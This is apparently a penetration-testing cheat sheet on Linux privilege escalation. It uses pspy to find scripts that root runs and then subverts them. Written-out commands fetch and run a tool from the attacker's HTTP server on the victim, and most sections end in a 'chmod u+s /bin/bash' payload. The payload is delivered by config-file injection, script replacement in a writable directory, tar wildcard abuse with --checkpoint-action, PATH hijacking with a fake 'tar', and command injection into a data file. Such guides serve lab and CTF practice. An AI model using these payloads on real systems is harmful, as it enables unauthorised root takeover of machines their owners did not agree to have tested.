## using pspy on a linux victim machine
make sure pspy is on your attacker kali machine and start an http server
start the server in the folder location with your tools (e.g. ~/tools)

```
python3 -m http.server 8000
```

grab from your victim machine:

```
wget http://<YOUR IP>:8000/pspy64
./pspy64
```

What your are looking for

First, look for anything with UID=0 (that means root is executing) then ask:

# 1. What exactly is root executing?
```bash
./pspy64
```

Example output:

```text
UID=0 PID=2434 | /bin/sh /opt/log-backup.sh
```

Investigate:

```bash
ls -lah /opt/log-backup.sh
cat /opt/log-backup.sh
```

# 2. Can I modify it?
```bash
ls -lah /opt/log-backup.sh
```

Example:

```text
-rwxr-xr-x 1 confluence confluence 20 Dec 13 09:00 /opt/log-backup.sh
```

Test write access:

```bash
echo test >> /opt/log-backup.sh
```

# 3. Can I modify a file it reads?
```bash
cat /opt/log-backup.sh
```

Example:

```bash
#!/bin/bash

source /opt/config.sh
tar -czf backup.tar.gz /var/log
```

Check the referenced file:

```bash
ls -lah /opt/config.sh
```

Can I write to it?

```bash
echo 'chmod u+s /bin/bash' >> /opt/config.sh
```

# 4. Can I modify the directory containing it?
```bash
ls -ld /opt
ls -ld /opt/scripts
```

Example:

```text
drwxrwxrwx 2 root root 4096 Dec 4 12:00 /opt/scripts
```

Replace the script:

```bash
mv backup.sh backup.sh.bak

echo '#!/bin/bash' > backup.sh
echo 'chmod u+s /bin/bash' >> backup.sh

chmod +x backup.sh
```

# 5. Is it calling other commands?
```bash
cat /opt/log-backup.sh
```

Example:

```bash
#!/bin/bash

tar -czf backup.tar.gz /var/log
gzip logs.txt
cp backup.tar.gz /backups/
```

Locate binaries:

```bash
which tar
which gzip
which cp
```

# 6. Is it using wildcards?
```bash
cat /opt/log-backup.sh
```

Example:

```bash
tar czf backup.tar.gz *
```

Potential wildcard abuse:

```bash
touch -- --checkpoint=1
touch -- "--checkpoint-action=exec=sh shell.sh"

echo "chmod u+s /bin/bash" > shell.sh
chmod +x shell.sh
```

# 7. Is it using relative paths?
```bash
cat /opt/log-backup.sh
```

Example:

```bash
#!/bin/bash

tar -cf backup.tar /var/log
```

Notice:

```text
tar
```

instead of:

```text
/bin/tar
```

Check PATH:

```bash
echo $PATH
```

Create malicious binary:

```bash
echo '#!/bin/bash' > tar
echo 'chmod u+s /bin/bash' >> tar

chmod +x tar
```

# 8. Is it reading input from somewhere writable?
```bash
cat /opt/log-backup.sh
```

Example:

```bash
#!/bin/bash

for user in $(cat /opt/users.txt)
do
    echo $user
done
```

Check permissions:

```bash
ls -lah /opt/users.txt
```

Inject commands:

```bash
echo '; chmod u+s /bin/bash' >> /opt/users.txt
```


